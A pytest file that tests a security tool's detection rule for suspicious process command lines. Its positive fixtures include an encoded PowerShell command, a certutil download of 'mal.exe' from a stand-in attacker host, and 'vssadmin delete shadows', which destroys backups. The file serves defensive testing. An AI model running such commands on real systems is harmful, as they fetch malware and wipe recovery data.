"""Automated tests for Detection Rule PROC-001 (Suspicious Command-Line Indicator)."""

from datetime import datetime, timezone
import pytest

from traceproof.detections.suspicious_process import SuspiciousProcessExecutionRule
from traceproof.models.event import SecurityEvent


def make_proc_event(
    event_id: str,
    process_name: str,
    command_line: str,
    user: str = "secops_admin",
    source_ip: str = "10.0.1.15",
    event_type: str = "process",
    action: str = "process_creation",
) -> SecurityEvent:
    return SecurityEvent(
        event_id=event_id,
        timestamp=datetime(2026, 10, 26, 10, 0, 0, tzinfo=timezone.utc),
        event_type=event_type,
        action=action,
        status="success",
        user=user,
        source_ip=source_ip,
        severity="low",
        details={
            "process_name": process_name,
            "command_line": command_line,
            "parent_process": "explorer.exe",
        },
    )


def test_suspicious_process_encoded_command_positive():
    rule = SuspiciousProcessExecutionRule()
    ev = make_proc_event(
        "p1",
        "powershell.exe",
        "powershell.exe -NoProfile -NonInteractive -EncodedCommand SQBFAFgA...",
    )

    alerts = rule.evaluate([ev])
    assert len(alerts) == 1
    alert = alerts[0]
    assert alert.rule_id == "PROC-001"
    assert alert.severity == "high"
    assert alert.observed_time_window["matched_indicator"] == "-encodedcommand"
    assert alert.observed_time_window["matched_field"] == "command_line"
    assert alert.supporting_event_ids == ("p1",)


def test_suspicious_process_certutil_positive():
    rule = SuspiciousProcessExecutionRule()
    ev = make_proc_event(
        "p2",
        "certutil.exe",
        "certutil.exe -urlcache -split -f http://evil.example/mal.exe",
    )

    alerts = rule.evaluate([ev])
    assert len(alerts) == 1
    assert alerts[0].observed_time_window["matched_indicator"] == "-urlcache"


def test_suspicious_process_shadow_deletion_positive():
    rule = SuspiciousProcessExecutionRule()
    ev = make_proc_event(
        "p3",
        "vssadmin.exe",
        "vssadmin delete shadows /all /quiet",
    )

    alerts = rule.evaluate([ev])
    assert len(alerts) == 1
    assert alerts[0].observed_time_window["matched_indicator"] == "vssadmin delete shadows"


def test_benign_processes_negative():
    rule = SuspiciousProcessExecutionRule()

    benign_events = [
        make_proc_event("b1", "notepad.exe", "notepad.exe C:\\notes\\todo.txt"),
        make_proc_event("b2", "python.exe", "python.exe -m pytest -v"),
        make_proc_event("b3", "powershell.exe", "powershell.exe -ExecutionPolicy Bypass -File build.ps1"),
        make_proc_event("b4", "git.exe", "git.exe status"),
    ]

    alerts = rule.evaluate(benign_events)
    assert len(alerts) == 0


def test_non_process_events_ignored():
    rule = SuspiciousProcessExecutionRule()
    ev = SecurityEvent(
        event_id="auth-1",
        timestamp=datetime(2026, 10, 26, 10, 0, 0, tzinfo=timezone.utc),
        event_type="authentication",
        action="login",
        status="failure",
        user="admin",
        source_ip="192.168.1.1",
        details={"command_line": "powershell -EncodedCommand AAA"},
    )

    alerts = rule.evaluate([ev])
    assert len(alerts) == 0


def test_malformed_and_missing_details():
    rule = SuspiciousProcessExecutionRule()
    ev = SecurityEvent(
        event_id="p-empty",
        timestamp=datetime(2026, 10, 26, 10, 0, 0, tzinfo=timezone.utc),
        event_type="process",
        action="spawn",
        status="success",
        user="admin",
        source_ip="10.0.0.1",
        details={},  # No command_line
    )

    alerts = rule.evaluate([ev, None])
    assert len(alerts) == 0
